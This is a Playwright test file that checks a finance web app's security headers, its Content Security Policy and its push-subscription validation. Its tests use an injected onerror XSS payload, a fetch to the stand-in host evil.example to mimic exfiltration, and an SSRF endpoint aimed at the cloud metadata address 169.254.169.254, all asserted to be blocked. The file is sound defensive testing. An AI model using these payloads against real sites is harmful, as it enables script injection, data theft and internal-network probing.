import { expect, test, type Page } from "@playwright/test";
import { signInAs } from "./support/auth";
import { E2E } from "./support/constants";

const PAGES = ["/home", "/spending", "/activity", "/recurring", "/accounts", "/settings"];
const nonceOf = (csp: string) => /'nonce-([^']+)'/.exec(csp)?.[1];

/** Every policy violation the page reports, from its first script on. */
async function recordViolations(page: Page) {
  const violations: string[] = [];
  await page.exposeFunction("reportViolation", (v: string) => violations.push(v));
  await page.addInitScript(() => {
    document.addEventListener("securitypolicyviolation", (e) => {
      (window as unknown as { reportViolation: (v: string) => void }).reportViolation(`${e.effectiveDirective} ${e.blockedURI} on ${location.pathname}`);
    });
  });
  return violations;
}

test.describe("security headers", () => {
  test("every page refuses framing and sniffing, and gets its own nonce", async ({ request }) => {
    const first = (await request.get("/login")).headers();
    expect(first).toMatchObject({ "x-frame-options": "DENY", "x-content-type-options": "nosniff", "referrer-policy": "strict-origin-when-cross-origin" });
    expect(first["x-powered-by"]).toBeUndefined();
    const second = (await request.get("/login")).headers();
    expect(nonceOf(first["content-security-policy"])).toBeTruthy();
    expect(nonceOf(second["content-security-policy"])).not.toBe(nonceOf(first["content-security-policy"]));
  });

  test("the policy breaks nothing: login and every tab load and run without a violation", async ({ page, context, baseURL }) => {
    const violations = await recordViolations(page);
    await page.goto("/login");
    // The page is a client component, so the button only works if its scripts ran.
    await page.route("**/auth/v1/authorize**", (route) => route.fulfill({ status: 200, body: "google" }));
    await page.getByRole("button", { name: "Sign in with Google" }).click();
    await expect(page).toHaveURL(/\/auth\/v1\/authorize/);

    await signInAs(context, E2E.allowedUser, baseURL!);
    for (const path of PAGES) {
      await page.goto(path);
      await expect(page.getByRole("heading", { level: 1 })).toBeVisible();
      await page.waitForLoadState("networkidle");
    }
    expect(violations).toEqual([]);
  });

  test("the policy stops injected scripts and foreign requests, and lets Plaid Link load", async ({ page, context, baseURL }) => {
    await context.route("https://cdn.plaid.com/**", (route) => route.fulfill({ contentType: "text/javascript", body: "window.plaidLoaded = true" }));
    await signInAs(context, E2E.allowedUser, baseURL!);
    await page.goto("/home");
    const result = await page.evaluate(async () => {
      const w = window as unknown as { injected?: boolean; plaidLoaded?: boolean };
      const div = document.createElement("div");
      div.innerHTML = '<img src="data:," onerror="window.injected = true">';
      document.body.append(div);
      const exfiltrated = await fetch("https://evil.example/", { mode: "no-cors" }).then(() => true, () => false);
      const script = document.createElement("script");
      script.src = "https://cdn.plaid.com/link/v2/stable/link-initialize.js";
      await new Promise((resolve) => {
        script.onload = script.onerror = resolve;
        document.head.append(script);
      });
      return { injected: w.injected ?? false, exfiltrated, plaidLoaded: w.plaidLoaded ?? false };
    });
    expect(result).toEqual({ injected: false, exfiltrated: false, plaidLoaded: true });
  });
});

test("push subscriptions only point at real push services", async ({ context, page, baseURL }) => {
  await signInAs(context, E2E.allowedUser, baseURL!);
  const response = await page.request.post("/api/notifications/subscriptions", {
    data: { subscription: { endpoint: "https://169.254.169.254/x", keys: { p256dh: "a", auth: "b" } }, enable: false },
  });
  expect(response.status()).toBe(400);
});
